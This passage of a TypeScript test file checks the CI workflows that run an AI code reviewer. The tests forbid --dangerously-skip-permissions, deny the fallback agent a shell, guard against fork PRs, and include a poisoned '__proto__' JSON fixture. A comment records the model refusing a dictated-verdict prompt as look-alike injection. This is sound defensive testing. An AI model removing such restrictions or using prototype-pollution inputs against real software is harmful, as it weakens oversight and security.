    if (invocation === null) throw new Error('the smoke step\'s engine invocation line was not found')
    expect(invocation[0], 'the smoke invocation does not pass --strict-mcp-config').toContain('--strict-mcp-config')
    expect(invocation[0], 'a --mcp-config would hand the reviewer MCP servers again')
      .not.toMatch(/(^|\s)--mcp-config(\s|=|$)/)
  })

  // #1511's third cause, pinned. The smoke prompt used to be
  // `Reply with exactly: VERDICT: PASS` — a health check that asks the model
  // to bypass its own judgement and emit a fixed attestation. That is
  // indistinguishable from an injected instruction, and the reviewer refused
  // it on exactly those grounds, 3/3 runs on #1510, reported as
  // `NO-VERDICT:engine-unavailable`. Measured on the installed binary, it is
  // refused even under a clean HOME, so the HOME fix alone does not settle
  // it: the prompt has to ask a QUESTION whose answer IS the verdict, so the
  // verdict is earned rather than dictated.
  it('asks the engine a question with a real answer, never to emit a fixed verdict string', () => {
    const text = fleetReviewJobText()
    expect(text, 'the smoke prompt is back to dictating a fixed verdict string — the exact shape #1511 was refused for')
      .not.toMatch(/Reply with exactly/i)
    const prompt = /smoke_prompt="\$\(printf[\s\S]*?\)"/.exec(text)
    if (prompt === null) throw new Error('the smoke prompt was not found — this rail would pass vacuously')
    expect(prompt[0], 'the smoke prompt asks the engine nothing').toContain('?')
    // Both verdicts have to be reachable from the prompt, or it is still
    // dictating one answer rather than asking for the right one.
    expect(prompt[0]).toContain('VERDICT: PASS')
    expect(prompt[0]).toContain('VERDICT: FAIL')
    // Single-quoted shell words: an apostrophe in the prompt would end the
    // quoting and mangle the invocation.
    const body = prompt[0].slice(prompt[0].indexOf("'"))
    expect(body.split("'").length % 2, 'the smoke prompt has an unbalanced apostrophe — the shell quoting is broken').toBe(1)
  })

  it('never imports the tool list across the head-YAML/base-checkout version boundary', () => {
    const text = fleetReviewJobText()
    // Any `bun -e` import naming REVIEWER_TOOLS is the deadlock, restored.
    for (const m of text.matchAll(/import \{([^}]*)\} from "\.\/orchestrator\/src\/review\.ts"/g)) {
      expect(m[1], 'a gate-time import names REVIEWER_TOOLS again — this deadlocks fleet/review for any PR that changes it')
        .not.toMatch(/\bREVIEWER_TOOLS\b/)
      // Same trap, same ban, for the #1460 HOME-isolation constants: they
      // are literals in `env:` precisely because importing them here would
      // deadlock the gate for the PR that introduced them.
      expect(m[1], 'a gate-time import names a REVIEWER_HOME_* / REVIEWER_CREDENTIALS_* symbol — this deadlocks fleet/review for any PR that changes it')
        .not.toMatch(/\bREVIEWER_(HOME_PREFIX|CREDENTIALS_RELPATH)\b/)
    }
  })

  // Scoped to the smoke-test step's own run: block — the job's surrounding
  // comments legitimately still say "opencode" in past tense (explaining
  // what #812 replaced), which a whole-job substring-absence check would
  // wrongly trip on its own historical explanation.
  it('smoke-tests claude, never opencode', () => {
    const block = fleetReviewJobText()
    const stepIdx = block.indexOf('\n      - name: Smoke-test the review engine\n')
    expect(stepIdx, 'smoke-test step not found').toBeGreaterThan(-1)
    const nextStepIdx = block.slice(stepIdx + 1).search(/\n {6}- name:/)
    const stepBlock = nextStepIdx === -1 ? block.slice(stepIdx) : block.slice(stepIdx, stepIdx + 1 + nextStepIdx)
    const runIdx = stepBlock.indexOf('\n        run: |\n')
    expect(runIdx, 'smoke-test run: block not found').toBeGreaterThan(-1)
    const runBlock = stepBlock.slice(runIdx)
    expect(runBlock).toContain('claude')
    expect(runBlock).not.toMatch(/\bopencode\b/)
  })

  it('classifies a smoke-test failure as engine-quota, engine-auth, engine-misconfigured, engine-unavailable, or engine-unreadable', () => {
    const text = fleetReviewJobText()
    for (const cause of ['engine-quota', 'engine-auth', 'engine-misconfigured', 'engine-unavailable', 'engine-unreadable']) {
      expect(text, `${cause} classification missing from the smoke-test step`).toContain(cause)
    }
  })

  it('never passes --dangerously-skip-permissions to the reviewer', () => {
    expect(fleetReviewYamlText()).not.toContain('--dangerously-skip-permissions')
  })

  // The engine order and the fallback toggle (fleet-review.yml's file
  // header): both must be repo variables read through the job env, exactly
  // like FLEET_REVIEW_MODEL — and review.ts must read the identical env vars
  // so the smoke step's branch and tolerance arms and the real review can
  // never disagree about which engine runs first or whether crossing is
  // armed.
  it('declares FLEET_REVIEW_PRIMARY (kimi default) and FLEET_REVIEW_FALLBACK (on default, off disables), and review.ts reads the identical env vars', () => {
    const text = fleetReviewJobText()
    const primary = /^\s*FLEET_REVIEW_PRIMARY:\s*(.+?)\s*$/m.exec(text)
    if (primary === null) throw new Error('FLEET_REVIEW_PRIMARY not set in the fleet-review job env')
    expect(primary[1]).toBe("${{ vars.FLEET_REVIEW_PRIMARY || 'kimi' }}")
    const fallback = /^\s*FLEET_REVIEW_FALLBACK:\s*(.+?)\s*$/m.exec(text)
    if (fallback === null) throw new Error('FLEET_REVIEW_FALLBACK not set in the fleet-review job env')
    expect(fallback[1]).toBe("${{ vars.FLEET_REVIEW_FALLBACK || 'on' }}")
    const review = readFileSync(join(process.cwd(), 'orchestrator', 'src', 'review.ts'), 'utf8')
    expect(review).toContain("process.env['FLEET_REVIEW_PRIMARY']")
    expect(review).toContain("process.env['FLEET_REVIEW_FALLBACK']")
    expect(review).toContain("process.env['FLEET_REVIEW_KIMI_MODEL']")
  })

  // The fallback reviewer must be a READ-ONLY reviewer in fact, not in name:
  // kimi's `-p` mode runs a full agent CLI (shell included) with no --tools
  // flag, so the only thing standing between "fallback reviewer" and
  // "arbitrary code execution next to the review key" is the committed
  // agent profile's tool allowlist, enforced again at execution time. These
  // rails pin the profile's shape the same way FLEET_REVIEWER_TOOLS is
  // pinned for claude.
  it('the committed fallback agent profile exists, allows exactly REVIEWER_TOOLS, and disallows the shell', () => {
    const profilePath = join(process.cwd(), 'orchestrator', 'reviewer-readonly.agent.md')
    expect(existsSync(profilePath), 'orchestrator/reviewer-readonly.agent.md is missing').toBe(true)
    const profile = readFileSync(profilePath, 'utf8')
    const toolsM = /^tools:\s*\n((?:\s*-\s*\S+\n)*)/m.exec(profile)
    if (toolsM === null) throw new Error('the fallback agent profile has no tools: allowlist — it would run with every tool, Bash included')
    const allowed = [...toolsM[1].matchAll(/^\s*-\s*(\S+)\s*$/gm)].map((x) => x[1])
    expect(allowed, 'the fallback profile\'s tool allowlist has drifted from REVIEWER_TOOLS')
      .toEqual([...REVIEWER_TOOLS])
    expect(profile, 'the fallback profile must disallow Bash even as a belt-and-braces deny')
      .toMatch(/^disallowedTools:/m)
    expect(profile).toMatch(/^\s*-\s*Bash\s*$/m)
    // The profile must not silently re-grow delegation: a reviewer that can
    // dispatch sub-agents is not the tool set the prompt promises.
    expect(profile).not.toMatch(/^subagents:\s*\*\s*$/m)
  })

  // And the fallback must actually RUN under that profile, in the smoke
  // step's tolerance arm and in review.ts's real fallback invocation alike.
  it('the smoke step\'s fallback arm invokes kimi under the committed profile with the stream-json envelope', () => {
    const text = fleetReviewJobText()
    expect(text, 'the smoke step\'s fallback arm does not invoke kimi').toContain('kimi --output-format stream-json -p "$smoke_prompt"')
    expect(text, 'the smoke step\'s fallback arm does not pass the read-only agent profile')
      .toMatch(/--agent-file "\$fallback_agent"/)
    expect(text, 'the fallback arm\'s profile path has drifted from the committed file')
      .toContain('orchestrator/reviewer-readonly.agent.md')
    const review = readFileSync(join(process.cwd(), 'orchestrator', 'src', 'review.ts'), 'utf8')
    expect(review, 'kimiArgs does not install the read-only agent profile').toContain("'--agent-file', REVIEWER_AGENT_FILE")
    // kimi never receives a claude model id and never an auto/yolo mode; its
    // own optional model override (FLEET_REVIEW_KIMI_MODEL) is the only
    // --model, and it is gated on being nonempty.
    const argsM = /export function kimiArgs[\s\S]*?\n\}/.exec(review)
    if (argsM === null) throw new Error('kimiArgs not found in review.ts')
    expect(argsM[0]).toContain("args.push('--model', input.model)")
    expect(argsM[0]).not.toMatch(/\byolo\b|--auto\b/)
    expect(argsM[0]).not.toContain('REVIEWER_MODEL')
  })

  // The tolerance arms' three guards in EACH direction, pinned: never on
  // engine-auth (an expired runner login stays loud), never when the
  // operator dial is off, never without the other engine's binary on PATH
  // (no half-run). Removing any guard makes this rail fail — the arms are
  // what keep one engine's outage from stopping the merge train AND what
  // keep it from becoming a silent pass. Since #1767 the operator dial
  // also gates the both-engine smoke blocks (a healthy primary no longer
  // excuses an untested fallback), so the dial appears four times; the
  // binary checks now name the RESOLVED binaries ($rev_binary / $fb_binary
  // — #1767 ask 2: one shared resolution place), never literals.
  it('the smoke step\'s fallback arms are gated on not-auth, the operator dial, and the other engine being on PATH — both directions', () => {
    const text = fleetReviewJobText()
    const armGuards = text.match(/\[ "\$engine_class" != "engine-auth" \]/g) ?? []
    expect(armGuards.length, 'expected exactly two tolerance arms (kimi-primary and claude-primary)').toBe(2)
    expect(text.match(/\[ "\$\{FLEET_REVIEW_FALLBACK:-on\}" != "off" \]/g)?.length).toBe(4)
    // The missing-binary pre-flight lives once, in `smoke_once` (#1508), and
    // every engine call goes through it; the tolerance arms additionally
    // refuse to cross without the other engine's binary on PATH.
    expect(text.match(/command -v "\$2" >\/dev\/null 2>&1/g)?.length).toBe(1)
    expect(text.match(/command -v "\$fb_binary" >\/dev\/null 2>&1/g)?.length).toBe(2)
    expect(text).toContain('smoke_engine kimi "$rev_binary" "$kimi_model_suffix" "kimi"')
    expect(text).toContain('smoke_engine claude "$rev_binary" "$rev_model" "claude"')
    // And the primary branch is selected from the RESOLVED engine — never
    // from an env var read directly — so the smoke test and the real review
    // smoke the same engine by construction (including the bootstrap
    // window, when the base checkout still resolves claude).
    expect(text).toContain('if [ "$rev_engine" = "kimi" ]; then')
    expect(text).toContain('console.log(JSON.stringify({ engine: inv.engine, binary: inv.binary, model: inv.model }))')
  })

  it('review.ts reads the reviewer model from FLEET_REVIEW_MODEL, defaulting to sonnet, not a bare literal', () => {
    const text = readFileSync(join(process.cwd(), 'orchestrator', 'src', 'review.ts'), 'utf8')
    expect(text).toMatch(/const REVIEWER_MODEL = process\.env\['FLEET_REVIEW_MODEL'\] \|\| 'sonnet'/)
  })

  it('review.ts no longer references an opencode binary or an OPENCODE_* env var anywhere', () => {
    const text = readFileSync(join(process.cwd(), 'orchestrator', 'src', 'review.ts'), 'utf8')
    expect(text).not.toMatch(/binary:\s*'opencode'/)
    expect(text).not.toContain('OPENCODE_CONFIG_DIR')
    expect(text).not.toContain('OPENCODE_DISABLE_PROJECT_CONFIG')
  })

  // The mandatory fork guard: a self-hosted runner must never process a
  // fork PR. Must be the job's literal FIRST step — before the checkout,
  // before the head export, before anything that could execute or even
  // just download something on the operator's own machine.
  it('the job\'s first step refuses a fork PR (self-hosted runner guard)', () => {
    const block = fleetReviewJobText()
    const stepsIdx = block.indexOf('\n    steps:\n')
    expect(stepsIdx, 'steps: key not found').toBeGreaterThan(-1)
    const afterSteps = block.slice(stepsIdx)
    const firstStepMatch = afterSteps.match(/\n {6}- name: (.+)\n/)
    expect(firstStepMatch, 'no first step found').not.toBeNull()
    expect(firstStepMatch?.[1]).toMatch(/fork/i)
  })

  it('the fork guard compares the PR head repo against this repo and fails closed on a mismatch', () => {
    const block = fleetReviewJobText()
    const guardIdx = block.search(/\n {6}- name: .*fork.*\n/i)
    expect(guardIdx, 'fork guard step not found').toBeGreaterThan(-1)
    const nextStepIdx = block.slice(guardIdx + 1).search(/\n {6}- name:/)
    const guardBlock = nextStepIdx === -1 ? block.slice(guardIdx) : block.slice(guardIdx, guardIdx + 1 + nextStepIdx)
    expect(guardBlock).toMatch(/head\.repo\.full_name/)
    expect(guardBlock).toMatch(/github\.repository/)
    expect(guardBlock).toContain('exit 1')
  })

  it('the fork guard is never itself gated by a step-level if: — it must always evaluate', () => {
    const block = fleetReviewJobText()
    const guardIdx = block.search(/\n {6}- name: .*fork.*\n/i)
    expect(guardIdx).toBeGreaterThan(-1)
    const nextStepIdx = block.slice(guardIdx + 1).search(/\n {6}- name:/)
    const guardBlock = nextStepIdx === -1 ? block.slice(guardIdx) : block.slice(guardIdx, guardIdx + 1 + nextStepIdx)
    expect(guardBlock).not.toMatch(/\n {8}if:/)
  })

  // The job-level timeout must always exceed the reviewer's own high-impact
  // wall-clock budget (review.ts's HIGH_IMPACT_TIMEOUT_MS) — otherwise the
  // JOB itself would kill an in-budget review before the engine's own
  // timeout ever got a chance to.
  it('the job timeout-minutes stays comfortably above the high-impact review budget (20 min)', () => {
    const block = fleetReviewJobText()
    const m = block.match(/\n {4}timeout-minutes:\s*(\d+)/)
    expect(m, 'timeout-minutes not found').not.toBeNull()
    const minutes = Number(m?.[1])
    expect(minutes).toBeGreaterThan(20)
  })
})

describe('rail: lane modes are runtime state, not source', () => {
  // orchestrator/ is high-impact and human-gated. If a lane's mode lived in
  // config.ts, flipping it from off to shadow would need a reviewed PR —
  // defeating the point of a runtime dial. Proven behaviorally: write a real
  // modes file and show readLaneModes()/loadLanes() actually pick the mode
  // up from its content, rather than grepping config.ts's source text for a
  // constant name (a check a refactor could break, or a hardcoded mode could
  // satisfy, without the underlying property changing either way).
  const dirs: string[] = []
  afterEach(() => {
    for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true })
  })

  function tempModesFile(modes: Record<string, unknown>): string {
    const dir = mkdtempSync(join(tmpdir(), 'fleet-guards-lane-modes-'))
    dirs.push(dir)
    const file = join(dir, 'lanes.json')
    writeFileSync(file, JSON.stringify(modes))
    return file
  }

  it('readLaneModes reads a lane mode from file content, not from source', () => {
    const file = tempModesFile({ backend: 'shadow' })
    expect(readLaneModes(file)).toEqual({ backend: { mode: 'shadow' } })
  })

  it('loadLanes turns a lane on from the modes file alone, with no source change', async () => {
    const file = tempModesFile({ ios: 'live' })
    const lanes = await loadLanes(process.cwd(), file)
    expect(lanes.find((l) => l.id === 'ios')?.mode).toBe('live')
    // Every other lane is untouched by that same file.
    expect(lanes.filter((l) => l.id !== 'ios').every((l) => l.mode === 'off')).toBe(true)
  })

  it('loadLanes applies the object shape on top of the LANES defaults', async () => {
    const file = tempModesFile({
      backend: { mode: 'shadow', engine: 'opencode', model: 'kimi-for-coding/k3-256k' },
    })
    const lanes = await loadLanes(process.cwd(), file)
    const backend = lanes.find((l) => l.id === 'backend')
    expect(backend).toMatchObject({ mode: 'shadow', engine: 'opencode', model: 'kimi-for-coding/k3-256k' })
    const ios = lanes.find((l) => l.id === 'ios')
    expect(ios).toMatchObject({ mode: 'off', engine: 'claude' })
    expect(ios?.model).toBeUndefined()
  })

  it('loadLanes carries the milestone dial onto the lane, unset by default (#1813)', async () => {
    const file = tempModesFile({ backend: { mode: 'shadow', milestone: 'M1 — single-device pilot' } })
    const lanes = await loadLanes(process.cwd(), file)
    expect(lanes.find((l) => l.id === 'backend')?.milestone).toBe('M1 — single-device pilot')
    // A lane the file does not name has NO milestone — the dial defaults to
    // off, so shipping the capability cannot silently narrow any lane's scope.
    expect(lanes.filter((l) => l.id !== 'backend').every((l) => l.milestone === undefined)).toBe(true)
  })

  it('loadLanes fails closed: a rejected override leaves the lane off', async () => {
    const file = tempModesFile({ backend: { mode: 'live', engine: 'wat' } })
    const rejections: string[] = []
    const lanes = await loadLanes(process.cwd(), file, (_id, reason) => { rejections.push(reason) })
    expect(lanes.find((l) => l.id === 'backend')?.mode).toBe('off')
    expect(rejections).toHaveLength(1)
    expect(rejections[0]).toMatch(/invalid engine/i)
  })

  // End-to-end proof of the PR #840 fleet/review finding: a poisoned
  // `__proto__` entry must not turn unlisted lanes live through prototype
  // inheritance. Raw JSON string — `tempModesFile({ "__proto__": ... })` would
  // set the fixture object's own prototype and JSON.stringify would drop the
  // key, silently neutering the test.
  it('loadLanes fails closed on a poisoned __proto__ entry: every lane except backend stays off', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'fleet-guards-lane-modes-'))
    dirs.push(dir)
    const file = join(dir, 'lanes.json')
    writeFileSync(file, '{"__proto__":{"mode":"live"},"backend":"shadow"}')
    const rejections: string[] = []
    const lanes = await loadLanes(process.cwd(), file, (_id, reason) => { rejections.push(reason) })
    expect(lanes.find((l) => l.id === 'backend')?.mode).toBe('shadow')
    expect(lanes.filter((l) => l.id !== 'backend').every((l) => l.mode === 'off')).toBe(true)
    expect(rejections).toHaveLength(1)
    expect(rejections[0]).toMatch(/unknown lane id/i)
  })
})

/**
 * `fleet/review` moved off `pull_request` and onto `merge_group` (#812): the
 * old trigger re-ran a non-author MODEL call — against a paid, weekly-quota'd
 * provider — on every push and every `gh pr update-branch`, and that call
 * volume is what exhausted the quota and made the repo unmergeable. That fix
 * had its own bug, found and fixed at #844: the job stayed in `ci.yml`,
 * gated by a job-level `if:` — but `ci.yml` ALSO triggers on `pull_request`,
 * so on every ordinary PR the job was still INSTANTIATED and merely skipped
 * by that `if:`, and GitHub treats a *skipped* required check as satisfying
 * it, exactly like a green one. #844 itself merged this way, with
 * `fleet/review` reporting "skipping" and no model review ever run. The real
 * fix was not a smarter `if:` — GitHub does not distinguish "correctly
 * skipped" from "should have blocked" once a job exists on the trigger at
 * all — so `fleet/review` moved into its OWN workflow file
 * (`fleet-review.yml`) at #848, on `workflow_dispatch` + `merge_group` only.
 *
 * #848's own trigger had a DIFFERENT bug, found on #848 itself:
 * `workflow_dispatch` is a repository-level event with no PR of its own, so
 * a dispatched run's check result — even a correct, passing one, verified
 * against #848's real run — never counts toward a PR's required contexts at
 * all. `gh pr view 848 --json statusCheckRollup` never listed it, and
 * `gh pr merge` refused with "the base branch policy prohibits the merge".
 * The fix here: trigger from the PR's OWN check suite — `pull_request`,
 * scoped to `types: [review_requested]` so it fires on exactly one signal
 * (#1158: a review being requested or re-requested from `llamenos-auto`, or
 * from `rhonda-rodododo` on the release PR), never on an ordinary push. The
 * `labeled` trigger this replaced could not reach a release PR at all, which
 * is #1114. A `pull_request`-triggered
 * run's check result attaches to the PR head SHA automatically, which is
 * what actually satisfies a required context — the same mechanism
 * `fleet/verify` already relies on. `merge_group` is dropped as a trigger
 * (see the "reports on merge_group" rail below for why that is safe today).
 *
 * Text assertions over the workflow files are the right instrument here, the
 * same reasoning `guards.test.ts` already applies to `orchestrator/src` argv
 * rails above: there is no runtime behaviour of a YAML trigger condition to
 * exercise, only the literal condition itself, and a regex over the source is
 * what a mutation to it actually breaks.
 *
 * `fleet/verify` moved out of `ci.yml` into its own `fleet-verify.yml` in
 * round 3 of #844 (CodeQL cache-poisoning — see the rail below this one for
 * why). `fleet/review` made the same move at #848 and changed its own
 * trigger again here, so this block now reads three files.
 */
describe('rail: fleet/review runs once per review request, not on every push', () => {
  const workflowYaml = (file: string): string =>
    readFileSync(join(process.cwd(), '.github', 'workflows', file), 'utf8')
  const ciYaml = (): string => workflowYaml('ci.yml')
  const fleetVerifyYaml = (): string => workflowYaml('fleet-verify.yml')
  const fleetReviewYaml = (): string => workflowYaml('fleet-review.yml')

  /** The text of one named job, from its `  <name>:` line up to (but not
   *  including) the next job at the same two-space indentation — matching
   *  every job key actually declared in the file, not a hardcoded guess at
   *  what might come next. */
  function jobBlock(text: string, name: string): string {
    const jobHeaderRe = /\n {2}([a-zA-Z0-9_-]+):\n/g
    const starts: { name: string; index: number }[] = []
    for (const m of text.matchAll(jobHeaderRe)) starts.push({ name: m[1] as string, index: m.index })
    const at = starts.findIndex((s) => s.name === name)
    if (at === -1) throw new Error(`no "${name}:" job found in this workflow file — the grep must not pass vacuously`)
    const end = at + 1 < starts.length ? starts[at + 1]?.index : text.length
    return text.slice(starts[at]?.index, end)
  }

  it('finds fleet-verify (fleet-verify.yml) and fleet-review (fleet-review.yml) as real jobs — the parser must not pass vacuously', () => {
    // #2813: the carrier name is a literal inside a per-event `name:`
    // expression (tests/orchestrator/required-context-creation.test.ts
    // evaluates it per event).
    expect(jobBlock(fleetVerifyYaml(), 'fleet-verify')).toContain("&& 'fleet/verify' ||")
    expect(jobBlock(fleetReviewYaml(), 'fleet-review')).toContain("&& 'fleet/review' ||")
  })

  // The load-bearing assertion of this whole rail, in its post-#844-fail-open
  // form: `fleet/review` must not exist as a job anywhere in `ci.yml` at all
  // — not gated by an `if:`, not skipped, ABSENT. A job that exists on
  // `ci.yml`'s `pull_request`/`push` trigger and is merely `if:`-gated to
  // skip on those events is exactly the regression this rail exists to catch
  // (a skipped required check satisfies branch protection same as a green
  // one), and re-adding the job under any `if:` reproduces it.
  it('ci.yml contains no job named fleet-review — the job must be ABSENT on pull_request, not skipped', () => {
    expect(() => jobBlock(ciYaml(), 'fleet-review')).toThrow()
  })

  it('ci.yml triggers on merge_group at the workflow level (ci-status, the repo\'s own required aggregate, still must report there)', () => {
    // Scoped to before the `jobs:` key: `merge_group` also appears in prose
    // comments and in job bodies (context field names, env vars), and this
    // assertion is specifically about the workflow's OWN `on:` block.
    const onBlock = ciYaml().split(/\njobs:\n/)[0] ?? ''
    expect(onBlock).toMatch(/\n {2}merge_group:/)
  })

  it('fleet-verify.yml triggers on merge_group AND pull_request, and nothing else with default-branch cache-write access', () => {
    const onBlock = fleetVerifyYaml().split(/\njobs:\n/)[0] ?? ''
    expect(onBlock).toMatch(/\n {2}pull_request:/)
    expect(onBlock).toMatch(/\n {2}merge_group:/)
    // The whole point of the split (see the CodeQL rail below): none of
    // these may appear at the top level, or CodeQL's
    // hasDefaultBranchCacheWriteAccess goes true again for this job.
    for (const cacheWriteEvent of ['push', 'workflow_dispatch', 'repository_dispatch', 'schedule']) {
      expect(onBlock).not.toMatch(new RegExp(`\\n {2}${cacheWriteEvent}:`))
    }
  })

  /**
   * #1124: a bare `pull_request:` means `[opened, synchronize, reopened]`,
   * and `fleet/verify` reads the PR's LIVE state inside the gate (a
   * trust-anchor sign-off on the exact head today, #2556; a `scope:<lane>`
   * grant when this was written, #1117 — removed by #3056). Giving a sign-off
   * is none of those three events, so before this fix nothing re-evaluated the
   * PR afterwards and the pre-sign-off verdict simply stood — observed live on
   * #1060, #1064 and #1072, all three carrying their grants and all three
   * still red.
   *
   * Pinned as a rail because the regression is invisible: dropping
   * `review_requested` (or reverting to a bare `pull_request:`) breaks
   * nothing that any other test or any workflow run would notice — the
   * gate keeps working perfectly, on stale input. The `types:` list must
   * also stay EXPLICIT: re-bare-ing the trigger silently drops
   * `review_requested` along with the explicitness.
   */
  it('fleet-verify.yml re-runs on review_requested, so live state changed after open (a sign-off) is actually consulted', () => {
    // #2815: the request reaches it through fleet-verify-re-evaluate.yml,
    // which triggers on exactly that and calls this file — never as one of
    // this file's own `pull_request` types (see required-context-creation.test.ts).
    const caller = workflowYaml('fleet-verify-re-evaluate.yml')
    const callerOn = caller.split(/\njobs:\n/)[0] ?? ''
    expect(callerOn).toMatch(/\n {2}pull_request:\n {4}types:\s*\[\s*review_requested\s*\]\n/)
    expect(caller).toMatch(/\n {4}uses: \.\/\.github\/workflows\/fleet-verify\.yml\n/)
    const onBlock = fleetVerifyYaml().split(/\njobs:\n/)[0] ?? ''
    expect(onBlock, 'fleet-verify.yml must be callable, or the re-evaluation cannot reach it').toMatch(/\n {2}workflow_call:/)
    // Scoped to the literal `pull_request:` trigger sub-block, not the whole
    // pre-`jobs:` text: this file's `on:` block carries prose comments that
    // legitimately name these events while explaining them, and a
    // whole-text match would pass on the explanation alone.
    const pullRequestBlock = onBlock.match(/\n {2}pull_request:\n((?: {4,}.*\n|\n)*)/)?.[0] ?? ''
    expect(pullRequestBlock.length, 'pull_request trigger sub-block not found').toBeGreaterThan(0)
    expect(pullRequestBlock, 'fleet-verify.yml must spell out pull_request types — a bare trigger silently excludes review_requested')
      .toMatch(/\n {4}types:\s*\[[^\]]*\]/)
    for (const type of ['opened', 'synchronize']) {
      expect(pullRequestBlock, `fleet-verify.yml must trigger on pull_request "${type}"`).toContain(type)
    }
    // #2816: a reopen over an unchanged head is a second `fleet/verify` carrier.
    expect(pullRequestBlock.match(/\n {4}types:.*/)?.[0] ?? '', 'reopened in fleet-verify.yml\'s own types is a second carrier (#2816)').not.toContain('reopened')
    expect(pullRequestBlock.match(/\n {4}types:.*/)?.[0] ?? '', 'review_requested in fleet-verify.yml\'s own types shadows its carrier (#2815)').not.toContain('review_requested')
  })

  // The load-bearing assertion for fleet-review.yml's own trigger list:
  // `pull_request` scoped to EXACTLY `types: [review_requested, synchronize]`
  // — never `labeled` (which #1158 retired) and never `opened` (which
  // re-enters through CODEOWNERS requesting the operator on almost every PR)
  // — plus `workflow_dispatch` for manual debugging, plus `merge_group`
  // (#1187 — see fleet-review-merge-group.test.ts for the arm that makes it
  // safe), and specifically never `push`.
  //
  // `synchronize` used to be forbidden here for the same reason `labeled`
  // and `opened` still are: every run was a model call, so one per push was
  // the quota burn #812 fixed. #1284 added it, and the reason it is safe is
  // NOT that the assertion was loosened — it is that a `synchronize` run
  // cannot reach the engine at all. That half is pinned by the
  // `republishOnly` rails further down this file, which assert
  // `decideReviewGate` refuses `run-engine` on such an event even when
  // `requested` is true. Both halves have to hold: this rail says the
  // trigger list is exactly these two actions, those rails say the second
  // one can only republish.
  //
  // `merge_group` used to be forbidden here, because a trigger with no
  // matching arm inside the job is the fail-open shape this whole rail
  // exists to catch. #1187 added the arm — a STEP that always runs on the
  // queue ref and always publishes a real verdict — so the trigger is now
  // REQUIRED instead: without it `fleet/review` cannot report on the queue's
  // synthetic commit at all, and a required context that never reports
  // leaves every entry at `AWAITING_CHECKS` forever.
  //
  // #2806 added `opened` (#2816 took `reopened` away again), on exactly `synchronize`'s terms:
  // republish-only (`REVIEW_REPUBLISH_ACTIONS`), so they cannot reach the
  // engine either. `opened` was banned because it "re-enters through
  // CODEOWNERS"; it does not when no entry owns a touched path, and #2805 sat
  // with no `fleet/review` check run at all because of it.
  // required-context-creation.test.ts is the rail that fails if a head event
  // stops creating the context.
  it('fleet-review.yml triggers on pull_request (the republish-only actions), workflow_call (review_requested, #2815), workflow_dispatch AND merge_group, and NEVER push', () => {
    const onBlock = fleetReviewYaml().split(/\njobs:\n/)[0] ?? ''
    expect(onBlock).toMatch(/\n {2}pull_request:\n {4}types:\s*\[\s*opened\s*,\s*synchronize\s*\]/)
    expect(onBlock).toMatch(/\n {2}workflow_dispatch:/)
    // The review request arrives through the caller, and ONLY a review
    // request: never a label, an edit or a push (the every-label and
    // every-push bugs), and never a carrier action (that is this file's).
    expect(onBlock).toMatch(/\n {2}workflow_call:/)
    const caller = workflowYaml('fleet-review-re-evaluate.yml')
    const callerOn = caller.split(/\njobs:\n/)[0] ?? ''
    expect(callerOn).toMatch(/\n {2}pull_request:\n {4}types:\s*\[\s*review_requested\s*\]\n/)
    expect(callerOn, 'fleet-review-re-evaluate.yml must never trigger on "push"').not.toMatch(/\n {2}(push|workflow_dispatch|merge_group|pull_request_target):/)
    expect(caller).toMatch(/\n {4}uses: \.\/\.github\/workflows\/fleet-review\.yml\n/)
    expect(caller, 'pass the review\'s secrets by name — `secrets: inherit` hands it every secret in the repo').not.toMatch(/\n\s+secrets:\s*inherit\s*\n/)
    // Scoped to the LITERAL pull_request trigger sub-block (from its own
    // `\n  pull_request:` line to the next 2-space-indented key), not the
    // whole pre-`jobs:` text — the file's own prose comments above `on:`
    // legitimately discuss why `synchronize` is absent, and a whole-text
    // check would fail on that explanation rather than on an actual second
    // `types:` entry.
    const pullRequestBlock = onBlock.match(/\n {2}pull_request:\n((?:\n| {4,}.*\n)*)/)?.[0] ?? ''
    expect(pullRequestBlock.length, 'pull_request trigger sub-block not found').toBeGreaterThan(0)
    // Scoped to the `types:` LINE itself, not the trigger sub-block: the
    // block's own prose legitimately explains why `synchronize` is there and
    // why `opened`/`labeled` are not, and a substring check over the whole
    // block would trip on that explanation rather than on a real entry.
    const typesLine = pullRequestBlock.match(/\n {4}types:.*/)?.[0] ?? ''
    expect(typesLine.length, 'pull_request types: line not found').toBeGreaterThan(0)
    for (const forbiddenType of ['labeled', 'edited', 'ready_for_review']) {
      expect(typesLine, `fleet-review.yml pull_request trigger must be review_requested + REVIEW_REPUBLISH_ACTIONS only — adding ${forbiddenType} reopens the every-label bug`)
        .not.toContain(forbiddenType)
    }
    const types = (typesLine.match(/\[([^\]]*)\]/)?.[1] ?? '').split(',').map((t) => t.trim()).filter((t) => t.length > 0)
    expect(types, 'every pull_request trigger of the carrier\'s own workflow must be republish-only')
      .toEqual([...REVIEW_REPUBLISH_ACTIONS])
    expect(onBlock, 'fleet-review.yml must never trigger on "push" — that reopens the every-push model-call bug')
      .not.toMatch(/\n {2}push:/)
    // #1187: present, and scoped to the one merge-queue event.
    expect(onBlock, 'fleet-review.yml must trigger on merge_group — a required context that cannot report on the queue ref stalls every entry forever')
      .toMatch(/\n {2}merge_group:\n {4}types:\s*\[\s*checks_requested\s*\]/)
  })

  /** The JOB-level `if:`, not a step's — always at exactly four-space
   *  indentation, always before `steps:`, in this file's own convention
   *  (matching `runs-on:`/`permissions:` at the same level). A step-level
   *  `if:` (e.g. `lint`'s `if: steps.changed.outputs.list != ''`) sits
   *  deeper, inside `steps:`, and must never be mistaken for this one. */
  function jobLevelIf(block: string): string {
    const beforeSteps = block.split(/\n {4}steps:\n/)[0] ?? block
    return beforeSteps.match(/\n {4}if:\s*(.+)/)?.[1] ?? ''
  }

  it('fleet/verify runs on merge_group (in addition to pull_request)', () => {
    const ifLine = jobLevelIf(jobBlock(fleetVerifyYaml(), 'fleet-verify'))
    expect(ifLine).toContain('merge_group')
    expect(ifLine).toContain('pull_request')
  })

  /**
   * #848 fixed the fail-open bug once, by moving the job out of `ci.yml`,
   * and then reintroduced the SAME bug class inside this very file: a
   * job-level `if: github.event_name == 'workflow_dispatch' ||
   * github.event.label.name == 'review'` on a job whose trigger is
   * `pull_request: types: [labeled]` — which GitHub cannot filter by label
   * VALUE — so applying ANY other label (e.g. `agent-dispatchable`) still
   * INSTANTIATES the job and the `if:` then SKIPS it, satisfying branch
   * protection with no review ever run. `fleet/review`'s own verdict on
   * this PR (#848's own follow-up) is what caught it before merge.
   *
   * The fix this rail pins: NO job-level `if:` at all, ever again. What
